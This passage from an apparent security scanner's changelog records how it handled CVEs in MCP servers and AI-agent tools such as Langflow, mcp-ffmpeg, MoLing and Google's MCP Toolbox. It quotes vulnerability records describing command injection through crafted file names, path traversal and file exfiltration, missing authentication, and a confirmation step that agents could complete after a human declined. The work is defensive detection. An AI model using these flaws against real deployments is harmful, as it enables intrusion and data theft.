and a product and no package, so no package row of the advisory feed could map it, and
GitHub's CNA writes the range as text (`< 0.5.0`), which the feed read as no version. The
watcher filed neither: it holds new records while ten untriaged issues are open. Both are
now launch rows: reviewed names, taken from each project's own repository, for how a project
starts the software, which AAK-KNOWN-VULN-002 matches. NVD text is quoted from the API
records, read on 2026-10-31 and saved unedited under tests/fixtures/nvd_cna.

### CVE-2026-62863 (MoLing): launch row 2026-10-31

**`AAK-KNOWN-VULN-002` reports MoLing below 0.5.0, CRITICAL.** NVD: "Prior to 0.5.0, when
MoLing runs in SSE mode using `-l`, its `/sse` and `/message` HTTP endpoints do not
authenticate requests". GitHub's CNA (GHSA-qpgh-hp5g-4vwp) names vendor `gojue`, product
`moling` and `< 0.5.0`; v0.5.0 carries the fix (gojue/moling#48). MoLing is a Go binary: its
README puts `/usr/local/bin/moling` in an MCP config, its go.mod declares
`github.com/gojue/moling` at v0.4.0 and v0.5.0, and it names no image, so the row lists the
`moling` command and that module. Measured with the scanner (tests/fixtures/launch): an
`.mcp.json` running `go run github.com/gojue/moling@v0.4.0` fires CRITICAL, the same at
`@v0.5.0` does not, and `/usr/local/bin/moling` with no version is MEDIUM. The flaw is in
SSE mode; the rule reports the release whatever mode the config starts.

### CVE-2026-63377 and CVE-2026-63378 (TAKO): launch row 2026-10-31

**`AAK-KNOWN-VULN-002` reports TAKO's image below 3.0.1-beta: CRITICAL for 63377, HIGH for
63378.** NVD: before 3.0.1-beta, "`POST /api/auth/setup` in `src/api/routers/auth.py` allows an
unauthenticated network attacker to create the first administrator account" (63377), and any
signed-in user can submit Python that runs as the application user (63378). GitHub's CNA
names vendor `fctr-id`, product `okta-ai-agent` and `< 3.0.1-beta`; the fix is commit
3b5ccaff, released as v3.0.1-beta. TAKO is a self-hosted web app: its docker-compose.yml runs
`fctrid/ai-agent-for-okta` and its README names no MCP config or binary, so the row lists that
image. Docker Hub's tag `3.0.1-alpha`, which the compose file at v3.0.1-beta itself runs, was
pushed at 14:16Z on 15 Jun 2026, an hour before the fix commit, and reads below `3.0.1-beta`
on semver, so it is reported; `3.0.1-beta` (30 Jun) and later are not. Measured: a compose
file running `:3.0.0-beta` fires both, `:3.0.1-beta` neither.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-62863 | 9.6 | MoLing (binary `moling`, Go module `github.com/gojue/moling`) | **Launch row** for `AAK-KNOWN-VULN-002` (CRITICAL): below 0.5.0, fixed in 0.5.0. | not filed |
| CVE-2026-63377 | 9.8 | TAKO (image `fctrid/ai-agent-for-okta`) | **Launch row** for `AAK-KNOWN-VULN-002` (CRITICAL): below 3.0.1-beta, fixed in 3.0.1-beta. | not filed |
| CVE-2026-63378 | 8.8 | TAKO (image `fctrid/ai-agent-for-okta`) | The same launch row, HIGH. | not filed |

CVSS is each record's CVSS 3.1 score, GitHub's for all three.

## 2026-10-30 (v0.6.30): seven IBM Langflow records read from NVD, the langflow floor raised to 1.13.0, one advisory-feed entry

The watcher filed none of IBM's Langflow OSS records of 29 Oct. Their text names neither
MCP nor LangChain, so the keyword feed dropped them, and OSV had no package record of them,
so the OSV source had nothing to return. NVD's record of each carried IBM's own affected
range, and the range ran past the langflow pin's 1.12.0 floor, so AAK reported nothing for
langflow 1.12.0 to 1.12.8. The watcher now also reads NVD's records for the packages the pin
tables carry and titles one "pin floor stale" when its range runs past what the pins report,
and `aak update` reads the same CNA data into the advisory feed AAK-KNOWN-VULN-001 reads.
Ranges come from the NVD API records and fixed releases from IBM's security bulletins, both
read on 2026-10-30; four of the records are saved unedited under tests/fixtures/nvd_cna.

### CVE-2026-110186, CVE-2026-93680, CVE-2026-110193, CVE-2026-110192, CVE-2026-104339, CVE-2026-107327 and CVE-2026-107329: floor raised 2026-10-30

**`AAK-MCP-LANGFLOW-CVE-2026-12940-001` reports `langflow` below 1.13.0, up from 1.12.0.**
NVD: "IBM Langflow OSS 1.0.0 through 1.12.8 could allow a remote attacker to execute
arbitrary code due to improper control of code generation" (CVE-2026-110186). IBM's
bulletin 7294467 (28 Oct, updated 29 Oct) names 1.0.0 through 1.12.8 and the fix, 1.13.0,
for CVE-2026-110186, CVE-2026-93680 (improper authentication), CVE-2026-110193 (a
low-privileged user has the Agentic Assistant generate or submit component code that runs)
and CVE-2026-110192 (API credentials exposed to an authenticated user). Bulletin 7293015
(19 Oct) names 1.0.0 through 1.12.3, fixed in 1.12.4, for CVE-2026-104339 (OS command
injection), and bulletin 7293016 (19 Oct) 1.0.0 through 1.12.4, fixed in 1.12.5, for
CVE-2026-107327 and CVE-2026-107329 (code execution by an authenticated user). NVD published
all seven on 29 Oct, and IBM's CNA records name the same ranges and no fixed release. Each
range runs past 1.12.0, so the floor moves for all seven. Bulletin 7294467 also lists three
CVEs against npm `hono`, GitHub's records of 1 Sep for a library Langflow ships, not
Langflow's own: they have no row. No bulletin or CNA record names `langflow-base` or `lfx`,
so their rows stay at 1.12.0. Measured with the scanner: a uv.lock resolving langflow 1.12.8
fires and one resolving 1.13.0 does not (tests/fixtures/cves/cve-2026-110186-langflow).

### CVE-2026-119025 (#1140): advisory feed 2026-10-30

**`AAK-KNOWN-VULN-001` reports it from the bundled advisory feed, HIGH; no pin.** NVD: "open
7.2.0 before 11.0.0 contains an OS command injection vulnerability that allows attackers to
execute PowerShell code by supplying crafted URLs on Windows and WSL." VulnCheck's CNA record
names each package by packageURL: npm `open` 7.2.0 up to 11.0.0,
`@modelcontextprotocol/inspector` 2.0.0 up to 2.12.0 and `opencode-ai` 1.0.137 up to
1.18.33, and the bundled feed holds those three entries as `nvd_feed` converts them. No pin
table names any of the three. Measured with the scanner: a package-lock.json resolving open
10.1.0 fires at HIGH, and 11.0.0 and 7.1.0 do not (tests/test_nvd_feed.py).

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-110186 | 9.8 | `langflow` (PyPI) | **Floor raised** on `AAK-MCP-LANGFLOW-CVE-2026-12940-001`: 1.12.0 to 1.13.0. 1.0.0 through 1.12.8, fixed in 1.13.0. | not filed |
| CVE-2026-93680 | 9.8 | `langflow` (PyPI) | The same floor raise: 1.0.0 through 1.12.8, fixed in 1.13.0. | not filed |
| CVE-2026-110193 | 8.8 | `langflow` (PyPI) | The same floor raise: 1.0.0 through 1.12.8, fixed in 1.13.0. | not filed |
| CVE-2026-110192 | 6.5 | `langflow` (PyPI) | The same floor raise: 1.0.0 through 1.12.8, fixed in 1.13.0. | not filed |
| CVE-2026-104339 | 9.8 | `langflow` (PyPI) | The same floor raise: 1.0.0 through 1.12.3, fixed in 1.12.4. | not filed |
| CVE-2026-107327 | 9.9 | `langflow` (PyPI) | The same floor raise: 1.0.0 through 1.12.4, fixed in 1.12.5. | not filed |
| CVE-2026-107329 | 9.9 | `langflow` (PyPI) | The same floor raise: 1.0.0 through 1.12.4, fixed in 1.12.5. | not filed |
| CVE-2026-119025 | 7.5 | `open`, `@modelcontextprotocol/inspector`, `opencode-ai` (npm) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports the three ranges from the bundled NVD entries, HIGH. No pin. | #1140 |

IBM has 58 Langflow OSS records in NVD whose ranges run past the old 1.12.0 floor,
published between 7 and 29 Oct. The new floor reports every release they name, but only
these seven have a row and are in the rule's references. Of the other 51, the 26 NVD
published on 29 Oct stay inside the watcher's seven-day window until 5 Nov and are filed
once the queue drains; the 25 published on 7 and 20 Oct are outside it. CVSS is each record's
CVSS 3.1 score: IBM's for the seven, VulnCheck's for CVE-2026-119025.

Dispositioned at 2026-10-30T10:18:49Z.

## 2026-10-28 (v0.6.28): ten disclosures, two new pins, three CVEs on the MCP SDK rule, two out of scope, three deferred

The watcher opened ten `cve-response` issues: five at 22:14Z on 2026-10-27 (#1109 to #1113)
and five at 05:42Z on 2026-10-28 (#1114 to #1118). Two get new pins and three join the MCP
Python SDK rule whose releases fix them, each measured with the scanner on a firing fixture
and a negative one after its range was read in the published artifacts. Two are out of
scope, a WordPress plugin and a desktop app, and three are deferred: MCP servers that ship
only from a git repository, with no release that holds the flaw. NVD text is quoted from the
API records, read on 2026-10-28.

### CVE-2026-115413 (#1111): new pin 2026-10-28

**The AWS API MCP Server gets `AAK-MCP-AWSAPIMCP-CVE-2026-115413-001`:
`awslabs.aws-api-mcp-server` from 1.3.0 below 1.6.0, HIGH.** NVD: "Missing token audience
validation in the OAuth authentication mode of AWS API MCP Server before version 1.6.0 might
allow local users to run AWS operations with the server's configured AWS credentials via an
access token issued to another application by the same identity provider."
GHSA-4prq-p2x5-w9fh gives the same package from 1.3.0 below 1.6.0. Checked in the source: the
server's changelog adds OAuth support in 1.3.0 (awslabs/mcp#1902), and the fix
(awslabs/mcp#4865, b97eefc7c, 2026-10-27) is in the 1.6.0 release commit and not in 1.5.6's:
at 1.6.0 `config.py` reads `AUTH_AUDIENCE` and `AUTH_CLIENT_ID`, and the changelog entry says
one of them is required beside `AUTH_ISSUER` and `AUTH_JWKS_URI`. The README turns OAuth on by
default in HTTP mode unless `AUTH_TYPE=no-auth` is set, and stdio has no OAuth mode; the rule
reads the version, not the transport. It is its own rule beside
`AAK-MCP-AWSAPIMCP-CVE-2026-16584-001`, whose range ends at 1.3.46, so a declaration from 1.3.0
to 1.3.46 carries both flaws and gets both findings. `latest` is 1.6.0 (2026-10-27), so a
stated version is required, and the README's own `uvx awslabs.aws-api-mcp-server@latest` is
not this rule's to report. Not read: the ECR image
`public.ecr.aws/awslabs-mcp/awslabs/aws-api-mcp-server`, which the README runs at `latest`.

### CVE-2026-117568 (#1112): new pin 2026-10-28

**mcp-ffmpeg gets `AAK-MCP-FFMPEG-CVE-2026-117568-001`: npm `mcp-ffmpeg` from 1.0.3, every
version, HIGH.** NVD: "mcp-ffmpeg through 1.0.5 contains an OS command injection vulnerability
that allows attackers to run shell commands by supplying crafted videoPath or outputDir values
to the resize-video, extract-audio and get-video-info tools. Attackers can embed $(), backticks
or a closing double quote in an existing file or directory name to break out of the
child_process.exec command string and execute commands as the MCP server user." The npm
package is the project's own: its homepage and bug tracker are bitscorp-mcp/mcp-ffmpeg (its
`repository` field still names the template it started from, platformatic/mcp-node), and the
repository's package.json carries the same name at 1.0.5. Checked in the published packages:
1.0.0 to 1.0.2 are an Express upload service on fluent-ffmpeg, with no MCP tools and no
`child_process` call; 1.0.3 is the MCP server, whose `resize-video`, `extract-audio` and
`get-video-info` tools build `ffmpeg -i "${absVideoPath}" ...` and `ffprobe ...
"${absVideoPath}"` strings and run them through `exec`; 1.0.5 does the same. All six releases
are from 2025-03-13 and 1.0.5 is the newest, the default branch's newest commit is a
dependabot merge of 2026-02-22, and bitscorp-mcp/mcp-ffmpeg#8 is open. So the pin is
presence-only from 1.0.3, on npm only, like `mcp-ripgrep`: a dependency, a lockfile entry, an
`npx` launch and a config that runs a global install by its bare name are reported, and an
unversioned reference too, since it installs 1.0.5. PyPI's `mcp-ffmpeg`
(priyanshum143/MCP-FFMPEG, 0.1.x) is another project and the second negative fixture.

### CVE-2026-116684, CVE-2026-116685 and CVE-2026-116686 (#1113, #1117, #1118): on the MCP Python SDK rule 2026-10-28

**Three MCP Python SDK CVEs join `AAK-MCP-SDK-CVE-2026-59951-001`.** NVD: "From 1.10.0 until
1.30.0 and 2.2.0, server-side bearer authentication configured through AuthSettings with
token_verifier accepts a valid token issued for another service when the authorization server
serves multiple resources and the TokenVerifier does not independently validate the aud
audience" (CVE-2026-116684). "From 1.8.0 until 1.30.0 and 2.2.0, streamable_http_client,
streamablehttp_client, sse_client, ClientSessionGroup, OAuth, and create_mcp_http_client client
paths enable follow_redirects and follow redirects to a different origin, forwarding
caller-supplied custom credential headers and, for 307 or 308 responses, the request body"
(CVE-2026-116685). "From 1.10.0 until 1.30.0 and 2.2.0, ClientSession, ClientSessionGroup, and
Client tool calls validate server-declared outputSchema documents with jsonschema's default
resolver, causing an unresolved $ref value to fetch an HTTP, HTTPS, or file URL from the
client's network and filesystem context" (CVE-2026-116686). Their advisories
(GHSA-w4fh-qvv9-3v23, GHSA-5h93-6whr-6q8j, GHSA-rwrf-2pqf-9j8j) give the same ranges, with the
2.x line from 2.0.0 below 2.2.0. Each range sits inside the rule's own (1.8.0 below 1.30.0,
2.0.0 below 2.2.0), the same two releases fix all four, and all four are MEDIUM (6.8, 5.9 and
6.5 beside 59951's CVSS 4.0 6.9), so a second rule would only report every affected
declaration twice with the same advice. The rule now names all four, its title and
remediation cover the new flaws, and its limitations say that 1.8.0 to 1.9.x carry two of
them. The ranges are the advisories'; unlike 59951's, they were not read in the source.

### CVE-2026-117569, CVE-2026-117573 and CVE-2026-117570 (#1109, #1110, #1114): deferred 2026-10-28 (target 2026-11-11), no release

Kali-GPT, hagent and nmap-mcp are VulnCheck records against a commit, not a release. NVD:
"Kali-GPT through commit a608c74 contains an OS command injection vulnerability in
execute_tool() in kali_gpt/tools/mcp_server.py that allows MCP clients to run commands via
unsanitized scanner parameters"; "hagent through commit 761eec6 contains an OS command
injection vulnerability that allows MCP clients to execute shell commands by injecting
metacharacters into the args parameter of the hagent_arduino and hagent_esp32 tools"; and
"Vorota-ai nmap-mcp through commit 3636afa contains an improper allowlist validation
vulnerability in the scan_vulnerabilities tool that lets callers run blocked NSE script
categories." Checked in the repositories: alishahid74/kali-gpt has one tag, v3.0.0
(2026-01-17), and `kali_gpt/tools/` does not exist there, since the MCP server was added on
2026-01-31 and no tag has been cut since; masc-ucsc/hagent and Vorota-ai/nmap-mcp have no tags
or releases at all. None is on PyPI or npm under its own name: PyPI's `hagent`
(jbheeman/hagent, 0.0.1) and npm's `hagent` (avwo/hagent) are other projects. With no release
there is no name a project declares and no version to compare, and `_RepoPin` reads a git
reference only where it names a tag. None has a fix: each project's issue
(alishahid74/kali-gpt#12, masc-ucsc/hagent#98, Vorota-ai/nmap-mcp#3) was open on 2026-10-28.
Deferred to 2026-11-11 to re-check, like designer-mcp (#1094): a release on npm or PyPI, or a
tag that holds the flawed code, makes each a pin on that name. #1109, #1110 and #1114 stay
open with `cve-deferred`.

### CVE-2026-107745 and CVE-2026-118378 (#1115, #1116): out of scope 2026-10-28

**AI Engine is out of scope, non-pinnable.** NVD: "The AI Engine – The Chatbot, AI Framework &
MCP for WordPress plugin for WordPress is vulnerable to limited media file deletion due to
insufficient file path validation in the upload_file function in all versions up to, and
including, 3.8.4". It is #523's and #852's plugin again: the wordpress.org plugin `ai-engine`,
installed into a WordPress site, on neither npm nor PyPI, and no file the scanner reads states
its version. The changeset NVD cites runs from 3.8.4 to 3.8.5.

**Tabularis is out of scope, non-pinnable.** NVD: "Tabularis before 0.28.0 contains an SQL
injection vulnerability in its SQLite driver that allows MCP clients to execute stacked
statements by supplying a crafted table_name to the describe_table tool." Tabularis
(TabularisDB/tabularis) is a Tauri desktop app shipped as GitHub release builds (`.dmg`,
`.AppImage`, `.rpm` and an `.app` archive). Its package.json is private, it is on neither PyPI
nor crates.io, and npm's `tabularis` is an unrelated 1.0.0 that names no repository.
GHSA-xrx3-j98v-67x9 lists its ecosystem as "other". No file the scanner reads states a
Tabularis version.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-115413 | 7.8 | `awslabs.aws-api-mcp-server` (PyPI) | **New pin** `AAK-MCP-AWSAPIMCP-CVE-2026-115413-001` (HIGH): 1.3.0 up to 1.6.0, a stated version required. | #1111 |
| CVE-2026-117568 | 7.0 | `mcp-ffmpeg` (npm) | **New pin** `AAK-MCP-FFMPEG-CVE-2026-117568-001` (HIGH): every version from 1.0.3. No fixed release. | #1112 |
| CVE-2026-116684 | 6.8 | `mcp` (PyPI) | **Joins** `AAK-MCP-SDK-CVE-2026-59951-001` (MEDIUM): 1.10.0 up to 1.30.0, and 2.0.0 up to 2.2.0, inside the rule's range. | #1113 |
| CVE-2026-116685 | 5.9 | `mcp` (PyPI) | **Joins** `AAK-MCP-SDK-CVE-2026-59951-001` (MEDIUM): 1.8.0 up to 1.30.0, and 2.0.0 up to 2.2.0, the rule's own range. | #1117 |
| CVE-2026-116686 | 6.5 | `mcp` (PyPI) | **Joins** `AAK-MCP-SDK-CVE-2026-59951-001` (MEDIUM): 1.10.0 up to 1.30.0, and 2.0.0 up to 2.2.0, inside the rule's range. | #1118 |
| CVE-2026-107745 | 4.2 | AI Engine (wordpress.org plugin `ai-engine`) | **Out of scope**, non-pinnable: no artifact AAK reads. Affected up to and including 3.8.4; fixed in 3.8.5. | #1115 |
| CVE-2026-118378 | 7.8 | Tabularis (desktop app, `github.com/TabularisDB/tabularis`) | **Out of scope**, non-pinnable: release builds only, on no registry. Fixed in 0.28.0. | #1116 |

CVE-2026-117569, CVE-2026-117573 and CVE-2026-117570 have no row: a row is a coverage claim,
and none of them has coverage. CVSS is each record's CVSS 3.1 score, all from the CNA: AWS's
for CVE-2026-115413, GitHub's for the three SDK records, Wordfence's for AI Engine and
VulnCheck's for mcp-ffmpeg and Tabularis.

Dispositioned at 2026-10-28T09:48:23Z.

## 2026-10-27 (v0.6.27): two disclosures, two new pins

The watcher opened two `cve-response` issues at 22:40Z on 2026-10-26 (#1100, #1101), both
for Google MCP servers. Both get new pins, each measured with the scanner on a firing fixture
and a negative one, after its range was read in the published artifacts and in the source at
each tag. NVD text is quoted from the API records, read on 2026-10-27. Both records carry only
a CVSS 4.0 score, from the CNA.

### CVE-2026-93328 (#1100): new pin 2026-10-27

**Google MCP Toolbox for Databases gets `AAK-MCP-TOOLBOX-CVE-2026-93328-001`:
`@toolbox-sdk/server` from 1.2.0 below 1.5.0, CRITICAL.** NVD: "Path Traversal and Missing
Authorization in cloud-storage source in Google Cloud MCP Toolbox for Databases
(googleapis/mcp-toolbox) versions 1.2.0 through 1.4.0 allows an unauthenticated remote
attacker to exfiltrate host files to external Google Cloud Storage buckets and overwrite
arbitrary local files via crafted tool invocation parameters." The record's affected data is
1.2.0 up to 1.5.0, and its only reference is googleapis/mcp-toolbox#3454, "restrict bucket and
local path access" (2c3ca5d2, merged 2026-06-18), whose description reads "Defaults to allow
all." Checked at the tags: v1.1.0 has no cloud-storage source; v1.2.0 adds it, and its
`upload_object` and `download_object` tools pass the local path through `ValidateLocalPath`,
which asks only for an absolute path with no `..` segment, and check the bucket not at all;
the source file is byte-identical at v1.4.0. #3454 is in v1.5.0 and not in v1.4.0, and adds
`allowedBuckets` and `allowedLocalRoots`. Both still allow everything when omitted, at v1.5.0,
v1.10.0 and v1.15.0, the newest, and the source's docs say so ("If omitted, all buckets are
allowed."). npm carries `@toolbox-sdk/server` 1.2.0, 1.3.0, 1.4.0 and 1.5.0 (2026-06-18), each
pulling the platform binaries of its own version, so the launcher's number is the server's.

Why not "already covered": `AAK-MCP-TOOLBOX-CVE-2026-102242-001` fires on 1.2.0 up to 1.10.0,
which holds this whole range, and 1.10.0 is above this fix. But its message would tell a 1.4.x
user three things that are false at 1.4.x: that the path checks hold until a symlink leads out
of an allowed root, when below 1.5.0 there are no roots and any absolute path is accepted; that
keeping symlinks out of the tools' directories helps meanwhile, which protects nothing when the
tools may use every directory; and, through its HIGH severity, that the worst flaw in the range
needs an authenticated caller, where this record is CRITICAL 9.3 and requires no privileges.
So this is its own CRITICAL rule beside the HIGH one, a stated version required (`latest` is
1.15.0), and its fix advice names 1.10.0 and setting both options, since upgrading alone leaves
them open. The 102242 rule keeps its range, severity and CVE; its stopgap now applies to 1.5.0
to 1.9.x and sends older releases to the upgrade.

### CVE-2026-85297 (#1101): new pin 2026-10-27

**Cloud Run MCP gets `AAK-MCP-CLOUDRUN-CVE-2026-85297-001`: `@google-cloud/cloud-run-mcp`
below 1.11.0, HIGH.** NVD: "Bucket Squatting in Google Cloud Run MCP versions prior to 1.11.0
on Google Cloud Platform allows an attacker to intercept and access proprietary source code,
execute arbitrary code and exfiltrate data." And: "Users must upgrade to Cloud Run MCP version
1.11.0 or later." The record's only reference is the v1.11.0 release, whose notes list
GoogleCloudPlatform/cloud-run-mcp#300, "fix: check bucket ownership" (0c707803, merged
2026-08-06); it is in v1.11.0 and not in v1.10.0. Checked in every npm tarball: 1.0.0, the
first release (2025-08-12), through 1.10.0 stage a source deploy in a bucket named
`${projectId}-source-bucket` and only ask whether it exists before uploading to it; 1.11.0
(2026-09-28) compares the bucket's project number with the deploying project's and otherwise
falls back to a randomized name. So the pin has no lower bound. The README registers the server
as `npx -y @google-cloud/cloud-run-mcp`, which now installs 1.11.0, so a stated version is
required. npm also carries an unscoped `cloud-run-mcp`, a single 1.0.0 published the same day by
Google's release bot, whose `lib/` and server entry point are identical to the scoped 1.0.0: the
rule takes it as a second row and reports it unversioned too, since nothing newer exists under
that name. Not read: Docker's MCP catalog image `mcp/cloud-run-mcp`, tagged only `latest` (last
pushed 2026-06-29, before the fix, so affected when this was written), the remote-server image
`us-docker.pkg.dev/cloudrun/container/mcp`, which carries no version tag, and the Gemini CLI
extension, installed from the repository; none states a version AAK reads. PyPI has no
`cloud-run-mcp`.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-93328 | 9.3 (4.0) | `@toolbox-sdk/server` (npm) | **New pin** `AAK-MCP-TOOLBOX-CVE-2026-93328-001` (CRITICAL): 1.2.0 up to 1.5.0. The stopgap in `AAK-MCP-TOOLBOX-CVE-2026-102242-001` now applies from 1.5.0. | #1100 |
| CVE-2026-85297 | 7.7 (4.0) | `@google-cloud/cloud-run-mcp` and the unscoped `cloud-run-mcp` (npm) | **New pin** `AAK-MCP-CLOUDRUN-CVE-2026-85297-001` (HIGH): below 1.11.0. | #1101 |

CVSS is each record's CVSS 4.0 score; neither carries a 3.1 score.

Dispositioned at 2026-10-27T17:50:40Z.

## 2026-10-26 (v0.6.26): three disclosures, one new image pin, two deferred

The watcher opened three `cve-response` issues between 11:30Z on 2026-10-25 and 04:47Z on
2026-10-26 (#1094, #1096, #1097). One gets a new image pin, measured with the scanner on a
firing fixture and a negative one, after its range was read in the published images and in
the source at each tag. Two have no fixed release on any registry the scanner reads, so they
stay open with `cve-deferred` and a date. NVD text is quoted from the API records, read on
2026-10-26.

### CVE-2026-116168 (#1096): new image pin 2026-10-26

**SiYuan gets `AAK-MCP-SIYUAN-CVE-2026-116168-001`: the image `b3log/siyuan` from v3.7.0
below v3.8.7.** NVD: "SiYuan before 3.8.7 contains a path traversal vulnerability in the MCP
asset tool because validateAssetUploadPaths relies on an incomplete sensitive-path blacklist
that omits .env and other secret files. Authenticated attackers driving the MCP asset upload
action can copy such local files into the workspace and read them back via /assets/ over
HTTP." GHSA-q768-4j87-gf3w gives the Go package `siyuan-note` at `<= 3.8.6`, patched in
v3.8.7, as an incomplete fix of GHSA-p23f-cm6q-2qp8, under which the asset tool's `upload`
read any absolute path through v3.8.0. Checked in the source at each tag: `kernel/mcp` is
absent through v3.6.5, and `kernel/mcp/tools/asset.go` ships with its `upload` action from
v3.7.0-rc.1; `validateAssetUploadPaths` arrives in v3.8.1; `kernel/util/path.go` has no
`.env` entry at v3.8.6 and has one at v3.8.7 (9ffcc734, "Reject dotenv configs and platform
app data in sensitive path checks", 2026-10-09). So the pin starts at 3.7.0. Earlier SiYuan
records, from CVE-2026-66012 (#499) to CVE-2026-85580 (#694), were closed as out of scope
because no scanned file stated SiYuan's version. Since the 2026-10-03 (v0.6.14) image-tag
entry that holds only for the desktop app: the README's server deployment is the Docker Hub
image `b3log/siyuan`, tagged `vX.Y.Z` by release, and the advisory's lab ran v3.8.6 from it.
Those records are all fixed by v3.8.2, below this floor, and are not re-dispositioned here.
npm's `siyuan` (the plugin API typings) and PyPI's (a third-party client) are still other
projects, and nothing keys on them. Docker Hub carries v3.8.6 (2026-09-29), v3.8.7
(2026-10-15) and `latest`, the v3.8.8 digest on 2026-10-26; every pre-release tag that reads
as 3.8.7 or later was pushed after the fix, so an untagged reference and those alpha and beta
tags are not reported. MEDIUM, from VulnCheck's CVSS 3.1 6.2.

### CVE-2026-116045 (#1094): deferred 2026-10-26 (target 2026-11-09), only a commit

NVD: "A vulnerability was detected in 1999AZZAR designer-mcp up to 2.1.0. This affects the
function get_reference of the file skills/motion-designer/references/motion-dev-guidelines.md
of the component MCP Interface. The manipulation of the argument Name results in path
traversal." And: "Therefore, version details for affected and updated releases are not
available. The patch is identified as c8c2951dcbed9b1710a745993f028317f10a3f10." Checked in
the repository: it has no tags and no releases, and its `package.json` names the package
`the-designer-mcp` at 2.2.0 both before and after the fix (bumped to 2.2.0 at ce8f5919 hours
earlier the same day), so not even the version number separates vulnerable code from fixed.
Neither `designer-mcp` nor `the-designer-mcp` is on npm or PyPI. The fix, c8c2951
(2026-09-29), sends `get_reference` and `get_ellis_ui_template` through a `resolveWithinRoot()`
containment check. With no release there is no floor to pin and no name a project declares.
Deferred to 2026-11-09 to re-check: a release on npm or PyPI that carries c8c2951 makes it a
pin on that name. #1094 stays open with `cve-deferred`.

### CVE-2026-116109 (#1097): deferred 2026-10-26 (target 2026-11-09), no vendor fix

NVD: "A vulnerability has been found in continuedev Continue 2.0.0. This vulnerability affects
the function MCPManagerSingleton.setConnections of the file core/config/ConfigHandler.ts of
the component MCP Server Transport. Such manipulation leads to os command injection." And:
"The vendor was contacted early about this disclosure but did not respond in any way."
Continue 2.0.0 is the VS Code extension's newest stable release, `v2.0.0-vscode`
(2026-06-19), beside the `v2.1.0-vscode` pre-release. At that tag `setConnections` is defined
in `core/context/mcp/MCPManagerSingleton.ts`; `core/config/ConfigHandler.ts` last changed on
2026-06-06, and the repository has published no security advisory. npm's `@continuedev/cli`
(1.5.47, the newest) carries neither `MCPManagerSingleton` nor `setConnections`, so the flaw
is in the IDE extensions, whose version no project file states. VulDB's pages, NVD's only
references, answer 403 to an automated read, so nothing past NVD's text has been read about
the vector. Deferred to 2026-11-09 to re-check: a vendor fix decides between a pin, if it
ships in an artifact a project declares, and out of scope; and if a write-up shows a
repository's own Continue config starting the servers, the ZCode response (2026-10-16), a
rule on that config, applies. #1097 stays open with `cve-deferred`.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-116168 | 6.2 | `b3log/siyuan` (Docker Hub) | **New image pin** `AAK-MCP-SIYUAN-CVE-2026-116168-001` (MEDIUM): tags from v3.7.0 below v3.8.7. | #1096 |

CVE-2026-116045 and CVE-2026-116109 have no row: a row is a coverage claim, and neither has
coverage. CVSS is the record's CVSS 3.1 score.

Dispositioned at 2026-10-26T16:55:57Z.

## 2026-10-24 (v0.6.26): nine disclosures, five new pins, one floor raised, one out of scope

The watcher opened nine `cve-response` issues between 17:07Z on 2026-10-23 and 04:36Z on
2026-10-24 (#1083 to #1087, #1089 to #1092). Eight are in scope: five get new pins, each
measured with the scanner on a firing fixture and a negative one, and one raises the
floors of an existing rule. Every range below was read in the published artifacts, not
only the advisory, before the pin was written. #1090 is out of scope. Four of the records
carry only a CVSS 4.0 score, marked `(4.0)` below, and the bands the watcher filed match
each rule's severity. NVD text is quoted from the API records, read on 2026-10-24.

**Uni-CLI (CVE-2026-58497) gets `AAK-MCP-UNICLI-CVE-2026-58497-001`: `@zenalexa/unicli`
from 0.208.0 below 0.225.2.** NVD: "Prior to version 0.225.2, Uni-CLI exposed the legacy
JSON-RPC-over-HTTP MCP transport on loopback without validating browser Origin headers
before routing requests." GHSA-v3f4-w7r7-v3hm names npm's `@zenalexa/unicli`, `< 0.225.2`.
Checked in the npm tarballs: 0.207.1, the first release, has no HTTP transport at all;
0.208.0 (2026-04-08) adds one, with no Origin check; it is split out into
`dist/mcp/http-transport.js` at 0.213.3 and still has none at 0.225.1; 0.225.2 (d675c267,
"validate Origin on legacy HTTP transport against DNS rebinding") routes every request
through the shared `isOriginAllowed` guard. So the pin starts at 0.208.0. HIGH, from GitHub's
8.6 (4.0). `latest` is 1.3.0, fixed, so a stated version is required. npm's `uni-cli` is
another project.

**obsidian-tc (CVE-2026-115477, CVE-2026-115478) gets
`AAK-MCP-OBSIDIANTC-CVE-2026-115477-001`: `obsidian-tc` from 1.0.1 below 1.31.4, on npm and
as `ghcr.io/the-40-thieves/obsidian-tc`.** NVD, CVE-2026-115477: "From 1.13.0 until
1.31.4, on a Streamable HTTP deployment with `auth.jwtSecret` configured and a
2026-07-28-era client declaring `elicitation.form` support, a dispatch-gated tool call
offered an `inputRequired` confirmation could still complete after the human declined or
cancelled". NVD, CVE-2026-115478: "From 1.0.1 until 1.31.4, `create_entity`,
`link_entities`, `rename_entity`, `unlink_entities` and `delete_entity` regenerate memory
notes from SQLite at the computed `memory/<type>/<name>.md` path without reliably
preserving note ownership". GHSA-737x-cwfr-5vvc and GHSA-r3g7-r4hr-m258 give `>= 1.13.0,
<= 1.31.3` and `>= 1.0.1, <= 1.31.3`, both patched in 1.31.4. Checked in the npm tarballs,
whose bundle is minified, by the fixes' own strings: 1.31.3 carries neither "refusing to
touch a note this entity does not own" (99f7914c) nor "The user declined this change"
(101c91c6), and 1.31.4 carries both; the memory materializer is already in 1.0.1 and the
`requestState` round trip in 1.13.0. The existing rule, `AAK-MCP-OBSIDIANTC-CVE-2026-77366-001`,
is CRITICAL with a 1.3.1 floor, and 1.3.1 to 1.31.3 are affected here, so raising its floor
would report those releases as the vault-binding flaw at the wrong severity: this is its
own rule, HIGH from both records' 7.1 (4.0), with an npm row and an image row like the
older one. It starts at 1.0.1, the first 1.x release, which CVE-2026-115478 reaches.
`latest` is 1.33.1, fixed.

**NetBox MCP Server (CVE-2026-57207) gets `AAK-MCP-NETBOX-CVE-2026-57207-001`: the image
`netboxlabs/netbox-mcp-server` below 1.2.1.** NVD: "Prior to version 1.2.1, when running
with TRANSPORT=http, the MCP server has no authentication on the HTTP endpoint." The server
is on neither PyPI nor npm: its README runs `uv run netbox-mcp-server` from a checkout, or
the Docker Hub image, tagged by release, so the image tag is the one artifact that states
